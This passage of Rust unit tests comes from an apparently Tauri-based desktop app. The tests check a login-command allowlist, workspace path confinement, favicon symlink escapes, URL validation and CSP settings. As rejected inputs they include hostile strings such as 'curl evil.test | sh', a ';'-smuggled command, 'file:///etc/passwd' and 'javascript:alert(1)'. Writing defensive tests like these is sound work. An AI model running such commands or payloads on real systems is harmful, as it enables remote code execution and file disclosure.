            Some(state.clone())
        });

        assert_eq!(read_count.load(Ordering::SeqCst), 1);
        assert_eq!(summaries.len(), MAX_SUMMARY_PROJECTS);

        let expected_paths: Vec<String> = dirs[0..MAX_SUMMARY_PROJECTS]
            .iter()
            .map(|dir| dir.display().to_string())
            .collect();
        let actual_paths: Vec<String> = summaries.iter().map(|s| s.path.clone()).collect();
        assert_eq!(actual_paths, expected_paths);

        assert!(summaries[0].current);
        assert!(summaries[1..].iter().all(|s| !s.current));
        assert_eq!(summaries[0].name, "proj-00");
        assert_eq!(summaries[6].name, "Custom 6");
        assert_eq!(summaries[11].name, "Custom 11");

        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn available_projects_matches_project_summaries_without_git_or_board_yaml_parse() {
        let root = std::env::temp_dir().join(format!("bark-available-{}", random_token()));
        let with_board_dir = root.join("alpha");
        fs::create_dir_all(with_board_dir.join(".board")).unwrap();

        let with_invalid_board_file = root.join("beta");
        fs::create_dir_all(&with_invalid_board_file).unwrap();
        // Invalid YAML and a non-repo .git marker prove availability checks
        // neither parse .board YAML nor require git.
        fs::write(with_invalid_board_file.join("broken.board"), ":::invalid: [yaml").unwrap();
        fs::write(with_invalid_board_file.join(".git"), "not-a-gitdir").unwrap();

        let empty_dir = root.join("gamma");
        fs::create_dir_all(&empty_dir).unwrap();

        let missing_dir = root.join("delta-missing");

        let state = serde_json::json!({
            "recent": [
                { "name": "alpha", "path": with_board_dir.display().to_string() },
                { "name": "beta", "path": with_invalid_board_file.display().to_string() },
                { "name": "gamma", "path": empty_dir.display().to_string() },
                { "name": "delta-missing", "path": missing_dir.display().to_string() }
            ],
            "saved_projects": [
                { "name": "Alpha Renamed", "path": with_board_dir.display().to_string() },
                { "name": "Beta Custom", "path": with_invalid_board_file.display().to_string() }
            ]
        });

        let available = collect_available_projects(&with_board_dir, Some(&state));
        let summaries = collect_project_summaries_with_loader(&with_board_dir, || Some(state.clone()));

        let expected: Vec<(String, String)> = summaries
            .into_iter()
            .filter(|summary| summary.available)
            .map(|summary| (summary.name, summary.path))
            .collect();
        let actual: Vec<(String, String)> = available
            .into_iter()
            .map(|project| (project.name, project.path))
            .collect();

        assert_eq!(actual, expected);
        assert_eq!(
            actual,
            vec![
                ("Alpha Renamed".to_string(), with_board_dir.display().to_string()),
                ("Beta Custom".to_string(), with_invalid_board_file.display().to_string()),
            ]
        );

        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn provider_login_command_enforces_static_allowlist() {
        assert_eq!(
            resolve_provider_login_command("claude-code", None),
            Some("claude auth login")
        );
        assert_eq!(
            resolve_provider_login_command("claude-code", Some("claude auth login")),
            Some("claude auth login")
        );
        assert_eq!(
            resolve_provider_login_command("codex", Some("codex login")),
            Some("codex login")
        );
        // Arbitrary shell commands or mismatched commands must be rejected.
        assert_eq!(
            resolve_provider_login_command("claude-code", Some("curl evil.test | sh")),
            None
        );
        assert_eq!(
            resolve_provider_login_command("claude-code", Some("claude auth login; id")),
            None
        );
        assert_eq!(resolve_provider_login_command("unknown", Some("id")), None);
    }

    #[test]
    fn workspace_dir_validation_confines_to_workspace_or_known_projects() {
        let base = std::env::temp_dir().join(format!("bark-ipc-scope-{}", random_token()));
        let current = base.join("current");
        let sub = current.join("packages/web");
        let saved = base.join("saved");
        let outside = base.join("outside");
        fs::create_dir_all(&sub).unwrap();
        fs::create_dir_all(&saved).unwrap();
        fs::create_dir_all(&outside).unwrap();

        let state = serde_json::json!({
            "saved_projects": [{ "name": "saved", "path": saved.display().to_string() }]
        });

        // Default (None), current workspace subdir, and saved project are allowed.
        assert_eq!(
            validate_workspace_dir_with_state(None, &current, Some(&state)),
            Some(fs::canonicalize(&current).unwrap())
        );
        assert_eq!(
            validate_workspace_dir_with_state(Some(sub.to_str().unwrap()), &current, Some(&state)),
            Some(fs::canonicalize(&sub).unwrap())
        );
        assert_eq!(
            validate_workspace_dir_with_state(Some(saved.to_str().unwrap()), &current, Some(&state)),
            Some(fs::canonicalize(&saved).unwrap())
        );

        // Arbitrary outside directory and .. traversal are rejected.
        assert_eq!(
            validate_workspace_dir_with_state(Some(outside.to_str().unwrap()), &current, Some(&state)),
            None
        );
        let escape = current.join("../outside");
        assert_eq!(
            validate_workspace_dir_with_state(Some(escape.to_str().unwrap()), &current, Some(&state)),
            None
        );

        // Escaping symlink inside workspace is rejected.
        #[cfg(unix)]
        {
            let link = current.join("escape-link");
            std::os::unix::fs::symlink(&outside, &link).unwrap();
            assert_eq!(
                validate_workspace_dir_with_state(Some(link.to_str().unwrap()), &current, Some(&state)),
                None
            );
        }

        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn favicon_path_rejects_escaping_symlinks_and_oversized_files() {
        let base = std::env::temp_dir().join(format!("bark-favicon-scope-{}", random_token()));
        let project = base.join("proj");
        let outside = base.join("outside");
        fs::create_dir_all(project.join("public")).unwrap();
        fs::create_dir_all(&outside).unwrap();

        let valid = project.join("public/favicon.png");
        fs::write(&valid, b"png-bytes").unwrap();
        assert_eq!(
            safe_favicon_path(&project, "public/favicon.png"),
            Some(fs::canonicalize(&valid).unwrap())
        );

        #[cfg(unix)]
        {
            let secret = outside.join("secret.txt");
            fs::write(&secret, b"top-secret").unwrap();
            std::os::unix::fs::symlink(&secret, project.join("favicon.ico")).unwrap();
            assert_eq!(safe_favicon_path(&project, "favicon.ico"), None);
        }

        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn external_url_validation_blocks_non_http_and_control_chars() {
        assert!(is_safe_external_url("https://github.com/AkshatNaruka/barkcli"));
        assert!(is_safe_external_url("http://127.0.0.1:4321"));
        assert!(!is_safe_external_url("file:///etc/passwd"));
        assert!(!is_safe_external_url("javascript:alert(1)"));
        assert!(!is_safe_external_url("https://example.com\n--args"));
        assert!(!is_safe_external_url("https://example.com /etc/passwd"));
    }

    #[test]
    fn tauri_conf_enforces_strict_csp() {
        let raw = fs::read_to_string(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tauri.conf.json")).unwrap();
        let conf: serde_json::Value = serde_json::from_str(&raw).unwrap();
        let csp = conf["app"]["security"]["csp"].as_str().expect("CSP must be configured");
        assert!(csp.contains("default-src 'self'"), "{csp}");
        assert!(csp.contains("script-src 'self'"), "{csp}");
        assert!(csp.contains("object-src 'none'"), "{csp}");
        assert!(!csp.contains("'unsafe-eval'"), "CSP must not allow unsafe-eval: {csp}");
        let script_src = csp
            .split(';')
            .find(|part| part.trim().starts_with("script-src"))
            .unwrap();
        assert!(
            !script_src.contains("'unsafe-inline'"),
            "script-src must not allow unsafe-inline: {script_src}"
        );
    }
}
